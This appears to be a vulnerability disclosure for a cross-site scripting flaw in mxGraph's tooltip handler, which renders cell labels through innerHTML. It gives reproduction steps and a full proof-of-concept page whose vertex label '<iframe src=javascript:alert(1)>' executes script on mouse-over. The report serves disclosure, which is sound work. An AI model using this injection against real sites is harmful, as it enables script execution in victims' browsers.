
poc detail

First download  the source code from github [GitHub - jgraph/mxgraph: mxGraph is a fully client side JavaScript diagramming library](https://github.com/jgraph/mxgraph)
and then put the poc.html into the folder mxgraph-master\javascript\examples,and open the poc.html with browser
mouse over the node  and then js code will be executed

![image](https://user-images.githubusercontent.com/51906841/193378245-6014d0e3-3eb3-439c-9b99-a2a06077ddbf.png)
here is the call stack 。when setooltips is true，mxTooltipHandler use show method  which use innerhtml to show the custom parameter

![image](https://user-images.githubusercontent.com/51906841/193378266-01d611dd-2257-441f-a5b7-ba6f44e24fb4.png)

poc.html

````
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="X-UA-Compatible" content="ie=edge">
    <title>Cell 的提示功能</title>

    <script>
        mxBasePath = '../src';
    </script>
    
    <script src="../src/js/mxClient.js"></script>

    <script>
        function main(container){
            if (!mxClient.isBrowserSupported())
            {
                mxUtils.error('Browser is not supported!', 200, false);
            }
            else
            {
             
                var graph = new mxGraph(container);
           
                graph.setEnabled(true);  
               
                graph.setResizeContainer(true); 
                
                graph.setCellsResizable(true); 

                graph.setTooltips(true)
               
                graph.getCursorForCell = function (cell) {
                    if (cell != null && cell.value != null && cell.vertex == 1) {
                        return 'pointer';
                    }
                };

                var parent = graph.getDefaultParent();
                
                graph.getModel().beginUpdate();
                try
                {
                    var v1 = graph.insertVertex(parent, null, '<iframe src=javascript:alert(1)>', 20, 20, 80, 30);
                    console.log(v1)
                    var v2 = graph.insertVertex(parent, null, 'Tooltip2', 200, 200, 80, 30);
                }
                finally
                {
                  
                    graph.getModel().endUpdate();
                }
            }
        };
    </script>

</head>
<body onload="main(document.getElementById('graphContainer'))">
    <div id="graphContainer"
        style="position:relative;overflow:hidden;width:321px;height:241px;background:url('editors/images/grid.gif');cursor:default;">
    </div>
</body>
</html>

